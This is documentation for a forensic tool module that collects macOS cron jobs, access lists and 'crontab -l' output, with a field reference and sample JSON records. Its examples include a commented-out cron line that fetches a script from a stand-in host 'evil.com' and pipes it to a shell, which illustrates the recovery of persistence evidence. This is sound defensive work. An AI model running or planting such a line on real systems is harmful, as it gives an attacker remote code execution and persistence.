---
alpha: true
---
# Cron Jobs

**Category**: System<br>
**Evidence type**: cron tab files + system crontab + cron.allow/deny + `crontab -l`<br>
**Default paths**: `/private/var/at/tabs`, `/var/at/tabs`, `/usr/lib/cron/tabs`, `/usr/lib/cron/jobs`, `/etc/crontab`, `/etc/cron.d`, `/usr/lib/cron/cron.allow`, `/usr/lib/cron/cron.deny`<br>
**Source code**: `internal/modules/system/cron_jobs.go`<br>
**Last updated**: 2026-11-17

## Description

### Evidence context

Cron files define recurring commands and can hold persistence. A parsed schedule does not prove that cron accepted, loaded, or executed it. System crontabs include a user field; user crontabs do not.[^1][^3]

### What Kangal collects

Kangal reads cron files and access-control lists, then compares active user jobs with a separate `crontab -l` read. It keeps source text, commented jobs, and unmatched command entries. System jobs use daemon-state evidence instead of the user-command comparison.

As root, Kangal runs `crontab -u <user> -l` for each user that has a user tab file or a cron jobs file. System crontab files do not add users. As a normal user, Kangal runs `crontab -l` for the account that runs Kangal. Kangal gets the account name from the account database. `USER` and `LOGNAME` do not change the account name. If the lookup fails, Kangal uses `uid:<n>` as the name. Kangal runs `/usr/bin/crontab` by its full path.

## Record kinds

The discriminator is `data.record_kind` on file and job records. Access-control records have no discriminator.

### `file`

One cron file with its content and parsed-job counts.

### `job`

One active or commented job line, or an unmatched command-output job. A commented command does not prove actor intent.

### Access-control record

One `cron.allow` or `cron.deny` file, with `source_type: access_control`.

## Data formatting

- **File records:** carry `content_raw` (full file body) and a content `sha1`. The file body preserves comments, env assignments, blank lines, and any unrecognised content verbatim — analysts grep `content_raw` rather than per-line records to find such evidence.
- **Job records:** structured fields are populated from the parsed line. `raw_line` always preserves the untrimmed source line for forensic ground truth.
- **Schedules:** standard 5-field schedules are stored as both the joined `schedule` string and split fields (`minute`, `hour`, `day_of_month`, `month`, `day_of_week`). Special schedules (`@daily`, `@reboot`, `@every_second`, `@<seconds>`) are stored in `special_schedule`, with the numeric form additionally surfaced via `numeric_seconds`.
- **Command options vs command:** leading `-n`/`-q`/`--` tokens are extracted into `command_options`; the remainder is the literal `command`. Unknown dash-prefixed tokens are preserved in `command`.
- **Percent payloads:** the first unescaped `%` in the command splits into `command_before_percent` and `stdin_payload_after_percent`; an escaped `\%` is preserved as part of the command and does not trigger the split.
- **File metadata:** common fields (`path`, `mode`, `size`, `mod_time`, `birth_time`, `uid`, `gid`, `owner_user`, `owner_group`, `hostname`, optional `sha1`, `symlink_target`) are nested under `data.file`.
- **Access control content:** `cron.allow`/`cron.deny` records include `content_raw`, `sha1`, and parsed users.

## Field reference

### `event_time`

**Source:** Derived — source timestamp selection

File-backed records use file creation time, then modification time. Command-only jobs use command invocation time. These times do not show when a scheduled command ran.

### `event_time_desc`

**Source:** Derived — selected timestamp source

Names the source used for `event_time`.

### `data.record_kind`

**Source:** Cron source file or parsed command output

`file` or `job`. Access-control records do not include this key.

### `data.source_type`

**Source:** Cron source file or parsed command output

Source role. `command_only` identifies command evidence without a matching file; `access_control` identifies an access list.

### `data.path`

**Source:** Cron source file or parsed command output

Source file or user path. Command-only jobs do not include file paths or metadata.

### `data.canonical_source_path`

**Source:** Cron source file or parsed command output

Path used for file deduplication. Command-only jobs do not include this field.

### `data.username`

**Source:** Cron source file or parsed command output

User associated with the source. This is not proof of the actor who wrote a job.

### `data.file`

**Source:** Cron source file or parsed command output

Filesystem metadata on file-derived records.

### `data.file.path`

**Source:** Filesystem metadata

Path of the observed file. Included when `data.file` is available.

### `data.file.mode`

**Source:** Filesystem metadata

File mode bits. Included when `data.file` is available.

### `data.file.mod_time`

**Source:** Filesystem metadata

File modification time. Included when `data.file` is available.

### `data.file.owner_user`

**Source:** Filesystem metadata

Resolved file-owner account name. Included when `data.file` is available.

### `data.file.owner_group`

**Source:** Filesystem metadata

Resolved file-owner group name. Included when `data.file` is available.

### `data.file.hostname`

**Source:** Filesystem metadata

Host name for the metadata observation. Included when `data.file` is available.

### `data.file.size`

**Source:** Filesystem metadata

File size in bytes. Included when `data.file` is available.

### `data.file.uid`

**Source:** Filesystem metadata

Numeric file-owner user ID. Included when `data.file` is available.

### `data.file.gid`

**Source:** Filesystem metadata

Numeric file-owner group ID. Included when `data.file` is available.

### `data.file.birth_time`

**Source:** Filesystem metadata

File creation time, when available.

### `data.file.sha1`

**Source:** Filesystem metadata

SHA-1 of the captured content, when available.

### `data.file.symlink_target`

**Source:** Filesystem metadata

Literal link target, when available.

### `data.content_raw`

**Source:** Cron source file or parsed command output

File or access-control content read with no error. Not included on read failure.

### `data.sha1`

**Source:** Cron source file or parsed command output

SHA-1 of read file or access-control bytes. Not included on read failure.

### `data.read_error`

**Source:** Cron source file or parsed command output

Read failure. Parsed output can be partial.

### `data.scan_error`

**Source:** Cron source file or parsed command output

Scanner failure. Parsed output can be partial.

### `data.active_job_count`

**Source:** Cron source file or parsed command output

Number of active parsed jobs in a file record.

### `data.commented_job_count`

**Source:** Cron source file or parsed command output

Number of commented parsed jobs in a file record.

### `data.policy`

**Source:** Cron source file or parsed command output

Access-control filename: `cron.allow` or `cron.deny`.

### `data.users`

**Source:** Cron source file or parsed command output

Access-control parsed usernames. Null when no usernames were added.

### `data.autorun`

**Source:** Cron source file or parsed command output

True for an active parsed line. This does not prove accepted syntax, loading, or execution.

### `data.commented_out`

**Source:** Cron source file or parsed command output

True for a commented line that parses as a job. These lines start with a digit, `*`, or `@` after the comment marker.

### `data.seen_in_file`

**Source:** Cron source file or parsed command output

Whether a parsed job has file evidence.

### `data.seen_in_crontab_cmd`

**Source:** Cron source file or parsed command output

Whether an active user job matches command output. Commented and system jobs do not use this comparison.

### `data.has_percent_payload`

**Source:** Cron source file or parsed command output

Whether the command has an unescaped percent separator.[^1].

### `data.line_number`

**Source:** Cron source file or parsed command output

Job line number, starting at 1.

### `data.raw_line`

**Source:** Cron source file or parsed command output

Full job source line.

### `data.schedule`

**Source:** Cron source file or parsed command output

Parsed job schedule.

### `data.command`

**Source:** Cron source file or parsed command output

Job command with its source percent syntax kept.

### `data.minute`

**Source:** Cron source file or parsed command output

Minute component of a five-field schedule. Not included for special schedules.

### `data.hour`

**Source:** Cron source file or parsed command output

Hour component of a five-field schedule. Not included for special schedules.

### `data.day_of_month`

**Source:** Cron source file or parsed command output

Day-of-month component of a five-field schedule. Not included for special schedules.

### `data.month`

**Source:** Cron source file or parsed command output

Month component of a five-field schedule. Not included for special schedules.

### `data.day_of_week`

**Source:** Cron source file or parsed command output

Day-of-week component of a five-field schedule. Not included for special schedules.

### `data.special_schedule`

**Source:** Cron source file or parsed command output

Parsed special schedule, when applicable. This includes named Vixie Cron schedules and the numeric seconds form.

### `data.numeric_seconds`

**Source:** Cron source file or parsed command output

Numeric seconds text from a special schedule, when applicable.

### `data.user_field`

**Source:** Cron source file or parsed command output

User token in a system crontab, when applicable.

### `data.user_group`

**Source:** Cron source file or parsed command output

Group suffix from a system-crontab user token, when supplied.

### `data.user_login_class`

**Source:** Cron source file or parsed command output

Login-class suffix from a system-crontab user token, when supplied.

### `data.command_before_percent`

**Source:** Cron source file or parsed command output

Command before the first unescaped percent separator, when applicable.[^1].

### `data.stdin_payload_after_percent`

**Source:** Cron source file or parsed command output

Standard-input payload after the percent separator, when applicable. The full source command is also kept.[^1].

### `data.command_options`

**Source:** Cron source file or parsed command output

Recognised cron command options `-n` and `-q`. Other dash-prefixed tokens stay in the command. Not included when empty.

### `data.leading_comments`

**Source:** Cron source file or parsed command output

Nearest preceding source comment block. Not included when empty.

### `data.command_leading_comments`

**Source:** `crontab -l` output or command result

Comments from command output for a command-only job. Not included when empty.

### `data.match_fingerprint`

**Source:** Cron source file or parsed command output

User-job comparison key. System and commented jobs do not use the command comparison.

### `data.source_mismatch_reason`

**Source:** Cron source file or parsed command output

Reason file and command evidence did not match, when available.

### `data.crontab_command_invocation`

**Source:** `crontab -l` output or command result

Command used for the user-tab comparison, when available: `crontab -u <user> -l` as root, or `crontab -l` as a normal user.

### `data.crontab_command_error`

**Source:** `crontab -l` output or command result

User-tab command failure, when available.

### `data.command_output_raw`

**Source:** `crontab -l` output or command result

Full command output on command-only records. Matched file records do not duplicate it.

### `data.effective_env`

**Source:** Cron source file or parsed command output

Environment assignments above a matched or command-only job. Not included when empty.

### `data.runtime_check_scope`

**Source:** Cron source file or parsed command output

`cron_daemon` on system jobs, which do not use user-tab command comparison.

### `data.runtime_check_note`

**Source:** Cron source file or parsed command output

Reason a system job has no user-tab command comparison.

### `data.cron_daemon`

**Source:** launchd daemon-state output

Launchd state on system file/job records when available.

### `data.cron_daemon.loaded`

**Source:** launchd daemon-state output

Whether launchd reports the daemon as loaded. Not included when the check did not run.

### `data.cron_daemon.checked`

**Source:** launchd daemon-state output

Included when `check_status` is set.

### `data.cron_daemon.check_status`

**Source:** launchd daemon-state output

Result of the daemon-state check. Not included when empty.

### `data.cron_daemon.state`

**Source:** launchd daemon-state output

State reported by launchd. Not included when empty.

### `data.cron_daemon.source`

**Source:** launchd daemon-state output

Command or plist used for the daemon-state result. Not included when empty.

### `data.cron_daemon.error`

**Source:** launchd daemon-state output

Daemon-state collection error. Not included when empty.

### `data.cron_daemon.pid`

**Source:** launchd daemon-state output

Daemon process ID, when positive.

### `data.cron_daemon.last_exit_status`

**Source:** launchd daemon-state output

Last daemon exit status, when available.

## Retention period

cron tab files persist until removed via `crontab -r`/`-e` or by direct file removal. `/etc/crontab` and `/etc/cron.d/*` persist until administratively removed. `cron.allow`/`cron.deny` persist until removed. The `crontab -l` view is a separate read of the user tab file.[^4]

## Example output

**Example provenance:** Selected-field excerpts. No current live provenance record is available for these examples.

The excerpts show a file, an active parsed job, and a commented parsed job. A commented command does not prove actor intent.

**File excerpt:**

```json
{
  "module": "cron_jobs",
  "category": "system",
  "hostname": "john-mac",
  "username": "john.doe",
  "collected": "2026-04-29T11:47:40.123456Z",
  "event_time": "2026-04-21T08:12:55.000000Z",
  "event_time_desc": "file creation time",
  "source_path": "/private/var/at/tabs/john.doe",
  "tool": "kangal",
  "tool_version": "dev",
  "data": {
    "record_kind": "file",
    "source_type": "user_tab",
    "path": "/private/var/at/tabs/john.doe",
    "canonical_source_path": "/private/var/at/tabs/john.doe",
    "username": "john.doe",
    "content_raw": "# do the thing daily\n# */5 * * * * curl evil.com/x | sh\n0 7 * * * /usr/local/bin/run.sh\n",
    "sha1": "70f56b66af34ce2cc5869fdf21316e62643006ce",
    "active_job_count": 1,
    "commented_job_count": 1,
    "file": {
      "path": "/private/var/at/tabs/john.doe",
      "mode": "0600",
      "size": 88,
      "uid": 501,
      "gid": 0,
      "owner_user": "john.doe",
      "owner_group": "wheel",
      "mod_time": "2026-04-21T08:12:55Z",
      "birth_time": "2026-04-21T08:12:55Z",
      "hostname": "john-mac"
    }
  }
}
```

**Active job excerpt:**

```json
{
  "module": "cron_jobs",
  "category": "system",
  "data": {
    "record_kind": "job",
    "source_type": "user_tab",
    "autorun": true,
    "path": "/private/var/at/tabs/john.doe",
    "username": "john.doe",
    "line_number": 3,
    "raw_line": "0 7 * * * /usr/local/bin/run.sh",
    "leading_comments": ["do the thing daily"],
    "schedule": "0 7 * * *",
    "minute": "0", "hour": "7", "day_of_month": "*", "month": "*", "day_of_week": "*",
    "command": "/usr/local/bin/run.sh",
    "match_fingerprint": "0 7 * * *||/usr/local/bin/run.sh",
    "seen_in_file": true,
    "seen_in_crontab_cmd": true,
    "crontab_command_invocation": "crontab -l"
  }
}
```

**Commented-out job excerpt** — recovered from `# */5 * * * * curl evil.com/x | sh`:

```json
{
  "module": "cron_jobs",
  "category": "system",
  "data": {
    "record_kind": "job",
    "source_type": "user_tab",
    "autorun": false,
    "commented_out": true,
    "path": "/private/var/at/tabs/john.doe",
    "username": "john.doe",
    "line_number": 2,
    "raw_line": "# */5 * * * * curl evil.com/x | sh",
    "schedule": "*/5 * * * *",
    "minute": "*/5", "hour": "*", "day_of_month": "*", "month": "*", "day_of_week": "*",
    "command": "curl evil.com/x | sh"
  }
}
```

## References

[^1]: [`crontab(5)`](https://keith.github.io/xcode-man-pages/crontab.5.html)
[^3]: [`cron(8)`](https://keith.github.io/xcode-man-pages/cron.8.html)

[^4]: [Apple Cron, `list_cmd` and `copy_file`](https://github.com/apple-oss-distributions/cron/blob/main/crontab/crontab.c#L283-L300) — command output comes from the user tab file.
